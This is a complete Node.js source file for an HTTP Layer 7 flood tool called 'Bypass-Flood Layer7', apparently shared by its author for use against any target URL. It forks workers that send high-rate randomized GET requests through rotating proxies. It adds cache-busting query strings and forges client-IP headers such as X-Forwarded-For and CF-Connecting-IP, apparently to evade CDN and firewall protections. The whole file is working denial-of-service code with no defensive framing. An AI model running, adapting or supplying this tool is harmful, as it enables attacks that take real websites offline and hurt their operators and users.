#!/usr/bin/env node
/*
 * Bypass-Flood Layer7 | Made by ghostbyte443
 * Pure Node.js Layer 7 HTTP flood tool
 * Usage: node bypassflood.js <target> <time> <rate> <threads> <proxy.txt>
 */

'use strict';

const http = require('http');
const https = require('https');
const fs = require('fs');
const cluster = require('cluster');
const { URL } = require('url');

// ============ BANNER ============
if (cluster.isMaster) {
  console.log(`
╔══════════════════════════════════════════════╗
║      Bypass-Flood Layer7 | ghostbyte443      ║
╠══════════════════════════════════════════════╣
║  Usage: node bypassflood.js <target> <time>  ║
║         <rate> <threads> <proxy.txt>         ║
╚══════════════════════════════════════════════╝
`);
}

// ============ ARGS ============
const args = process.argv.slice(2);
const TARGET = args[0];
const TIME = parseInt(args[1], 10) || 60;
const RATE = parseInt(args[2], 10) || 100;
const THREADS = parseInt(args[3], 10) || 10;
const PROXY_FILE = args[4] || 'proxy.txt';

if (!TARGET) {
  console.error('[!] Missing target. Example: node bypassflood.js https://target.com 60 100 50 proxy.txt');
  process.exit(1);
}

// ============ HEADER POOLS ============
const USER_AGENTS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36 Edg/124.0.0.0',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36',
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
];

const ACCEPTS = [
  'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8',
  'application/json, text/plain, */*',
  '*/*',
  'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
];

const ACCEPT_LANGS = [
  'en-US,en;q=0.9',
  'en-GB,en;q=0.8',
  'fil-PH,fil;q=0.9,en;q=0.8',
  'en-US,en;q=0.9,es;q=0.8',
];

const SEC_CH_UA = [
  '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
  '"Chromium";v="123", "Not:A-Brand";v="24", "Google Chrome";v="123"',
  '"Firefox";v="125", "Gecko";v="125"',
];

const rand = (arr) => arr[Math.floor(Math.random() * arr.length)];
const rint = (min, max) => Math.floor(Math.random() * (max - min + 1)) + min;
const randIP = () => `${rint(1,254)}.${rint(1,254)}.${rint(1,254)}.${rint(1,254)}`;

// ============ TARGET PARSE ============
let tURL;
try {
  tURL = new URL(TARGET);
} catch (e) {
  console.error('[!] Invalid target URL.');
  process.exit(1);
}
const IS_HTTPS = tURL.protocol === 'https:';
const HOST = tURL.hostname;
const PORT = tURL.port || (IS_HTTPS ? 443 : 80);
const BASE_PATH = tURL.pathname || '/';
const HOST_HEADER = tURL.host;

// ============ HEADER BUILDER ============
function buildHeaders() {
  return {
    'User-Agent': rand(USER_AGENTS),
    'Accept': rand(ACCEPTS),
    'Accept-Language': rand(ACCEPT_LANGS),
    'Accept-Encoding': 'gzip, deflate, br',
    'Connection': 'keep-alive',
    'Cache-Control': 'no-cache',
    'Pragma': 'no-cache',
    'Upgrade-Insecure-Requests': '1',
    'Referer': `${tURL.protocol}//${HOST_HEADER}/`,
    'Origin': `${tURL.protocol}//${HOST_HEADER}`,
    'X-Forwarded-For': randIP(),
    'X-Real-IP': randIP(),
    'CF-Connecting-IP': randIP(),
    'True-Client-IP': randIP(),
    'X-Requested-With': 'XMLHttpRequest',
    'sec-ch-ua': rand(SEC_CH_UA),
    'sec-ch-ua-mobile': Math.random() > 0.5 ? '?0' : '?1',
    'sec-ch-ua-platform': rand(['"Windows"', '"macOS"', '"Linux"', '"Android"']),
    'Sec-Fetch-Dest': 'document',
    'Sec-Fetch-Mode': 'navigate',
    'Sec-Fetch-Site': 'same-origin',
    'Sec-Fetch-User': '?1',
  };
}

// ============ PROXY LOADER ============
function loadProxies(file) {
  try {
    const lines = fs.readFileSync(file, 'utf8')
      .split(/\r?\n/)
      .map(l => l.trim())
      .filter(l => l && !l.startsWith('#'));
    return lines.map(p => {
      // support user:pass@ip:port or ip:port
      const m = p.match(/^(?:([^:@]+):([^@]+)@)?([^:]+):(\d+)$/);
      if (!m) return null;
      return { user: m[1] || null, pass: m[2] || null, host: m[3], port: parseInt(m[4], 10) };
    }).filter(Boolean);
  } catch (e) {
    return [];
  }
}

function shuffle(a) {
  for (let i = a.length - 1; i > 0; i--) {
    const j = Math.floor(Math.random() * (i + 1));
    [a[i], a[j]] = [a[j], a[i]];
  }
  return a;
}

// ============ MASTER ORCHESTRATOR ============
if (cluster.isMaster) {
  let proxies = loadProxies(PROXY_FILE);
  if (proxies.length === 0) {
    console.log(`[i] No proxies loaded (file: ${PROXY_FILE}) -> direct mode.`);
  } else {
    shuffle(proxies);
    console.log(`[i] Loaded ${proxies.length} proxies.`);
  }

  console.log(`[i] Target : ${TARGET}`);
  console.log(`[i] Time   : ${TIME}s | Rate: ${RATE} req/s/thread | Threads: ${THREADS}`);
  console.log(`[i] Mode   : ${proxies.length ? 'PROXY' : 'DIRECT'}`);
  console.log('');

  let totalSent = 0;
  let totalErr = 0;
  let statusCount = {};
  const startTime = Date.now();

  // Fork workers
  for (let i = 0; i < THREADS; i++) {
    const worker = cluster.fork();
    worker.send({
      proxies: shuffle(proxies.slice()),
      host: HOST,
      port: PORT,
      hostHeader: HOST_HEADER,
      isHttps: IS_HTTPS,
      basePath: BASE_PATH,
      rate: RATE,
      endAt: startTime + TIME * 1000,
    });
  }

  cluster.on('message', (worker, msg) => {
    if (msg.type === 'stat') {
      totalSent += msg.sent;
      totalErr += msg.err;
      for (const code in msg.codes) {
        statusCount[code] = (statusCount[code] || 0) + msg.codes[code];
      }
    }
  });

  // Live stats every second
  let lastSent = 0, lastErr = 0;
  const statInterval = setInterval(() => {
    const elapsed = (Date.now() - startTime) / 1000;
    const rps = totalSent - lastSent;
    const eps = totalErr - lastErr;
    lastSent = totalSent;
    lastErr = totalErr;
    process.stdout.write(
      `\r[${elapsed.toFixed(0)}s] Sent: ${totalSent} | RPS: ${rps} | Errors: ${totalErr} (+${eps})`
    );
  }, 1000);

  // End timer
  setTimeout(() => {
    clearInterval(statInterval);
    console.log('\n');
    console.log('════════════════ FINAL SUMMARY ════════════════');
    console.log(`Total sent   : ${totalSent}`);
    console.log(`Total errors : ${totalErr}`);
    console.log(`Duration     : ${((Date.now() - startTime) / 1000).toFixed(1)}s`);
    console.log(`Avg RPS      : ${(totalSent / ((Date.now() - startTime) / 1000)).toFixed(1)}`);
    console.log('Status codes :', statusCount);
    console.log('═══════════════════════════════════════════════');

    for (const id in cluster.workers) {
      cluster.workers[id].kill();
    }
    setTimeout(() => process.exit(0), 500);
  }, TIME * 1000 + 500);

} else {
  // ============ WORKER ============
  const crypto = require('crypto');
  let cfg = null;
  let proxies = [];
  let proxyIdx = 0;
  let sent = 0;
  let err = 0;
  let codes = {};

  // Keep-alive agents
  const httpAgent = new http.Agent({ keepAlive: true, maxSockets: Infinity });
  const httpsAgent = new https.Agent({ keepAlive: true, maxSockets: Infinity });

  process.on('message', (m) => {
    cfg = m;
    proxies = m.proxies || [];
    start();
  });

  function nextProxy() {
    if (proxies.length === 0) return null;
    const p = proxies[proxyIdx % proxies.length];
    proxyIdx++;
    return p;
  }

  function cacheBuster(base) {
    const r = crypto.randomBytes(4).toString('hex');
    const sep = base.includes('?') ? '&' : '?';
    return `${base}${sep}_=${r}&x=${rinth()}`;
  }
  function rinth() { return Math.random().toString(36).slice(2, 10); }

  function sendRequest() {
    if (!cfg || Date.now() >= cfg.endAt) return;
    const path = cacheBuster(cfg.basePath);
    const headers = buildHeaders();
    headers['Host'] = cfg.hostHeader;
    headers['Content-Length'] = '0';

    const proxy = nextProxy();
    const options = {
      method: 'GET',
      headers,
      agent: false,
      timeout: 10000,
    };

    let req;

    try {
      if (proxy) {
        // Proxy via CONNECT (HTTPS) or absolute URL (HTTP)
        if (cfg.isHttps) {
          // Use CONNECT tunnel
          const connectReq = http.request({
            host: proxy.host,
            port: proxy.port,
            method: 'CONNECT',
            path: `${cfg.host}:${cfg.port}`,
            headers: {
              'Host': `${cfg.host}:${cfg.port}`,
              ...(proxy.user ? { 'Proxy-Authorization': 'Basic ' + Buffer.from(`${proxy.user}:${proxy.pass}`).toString('base64') } : {})
            },
            timeout: 8000,
          });
          connectReq.on('connect', (res, socket) => {
            if (res.statusCode !== 200) { err++; return; }
            req = https.request({
              host: cfg.host,
              port: cfg.port,
              path,
              method: 'GET',
              headers,
              socket,
              agent: false,
              servername: cfg.host,
              timeout: 10000,
            }, onResp);
            req.on('error', () => { err++; });
            req.on('timeout', () => { req.destroy(); err++; });
            req.end();
          });
          connectReq.on('error', () => { err++; });
          connectReq.on('timeout', () => { connectReq.destroy(); err++; });
          connectReq.end();
          return;
        } else {
          // HTTP proxy
          options.host = proxy.host;
          options.port = proxy.port;
          options.path = `${cfg.isHttps ? 'https' : 'http'}://${cfg.hostHeader}${path}`;
          headers['Proxy-Connection'] = 'keep-alive';
          if (proxy.user) {
            headers['Proxy-Authorization'] = 'Basic ' + Buffer.from(`${proxy.user}:${proxy.pass}`).toString('base64');
          }
          req = http.request(options, onResp);
        }
      } else {
        // Direct
        if (cfg.isHttps) {
          req = https.request({
            host: cfg.host,
            port: cfg.port,
            path,
            method: 'GET',
            headers,
            agent: httpsAgent,
            servername: cfg.host,
            timeout: 10000,
          }, onResp);
        } else {
          req = http.request({
            host: cfg.host,
            port: cfg.port,
            path,
            method: 'GET',
            headers,
            agent: httpAgent,
            timeout: 10000,
          }, onResp);
        }
      }

      req.on('error', () => { err++; });
      req.on('timeout', () => { req.destroy(); err++; });
      req.end();

    } catch (e) {
      err++;
    }
  }

  function onResp(res) {
    // drain
    res.on('data', () => {});
    res.on('end', () => {
      codes[res.statusCode] = (codes[res.statusCode] || 0) + 1;
    });
  }

  function start() {
    const interval = Math.max(1, Math.floor(1000 / cfg.rate));
    const timer = setInterval(() => {
      if (Date.now() >= cfg.endAt) {
        clearInterval(timer);
        // Final report
        process.send({ type: 'stat', sent, err, codes });
        setTimeout(() => process.exit(0), 100);
        return;
      }
      sendRequest();
      sent++;
      // Report to master every 1s
    }, interval);

    const reportTimer = setInterval(() => {
      if (sent > 0 || err > 0) {
        process.send({ type: 'stat', sent, err, codes });
        sent = 0; err = 0; codes = {};
      }
      if (Date.now() >= cfg.endAt) clearInterval(reportTimer);
    }, 1000);
  }
}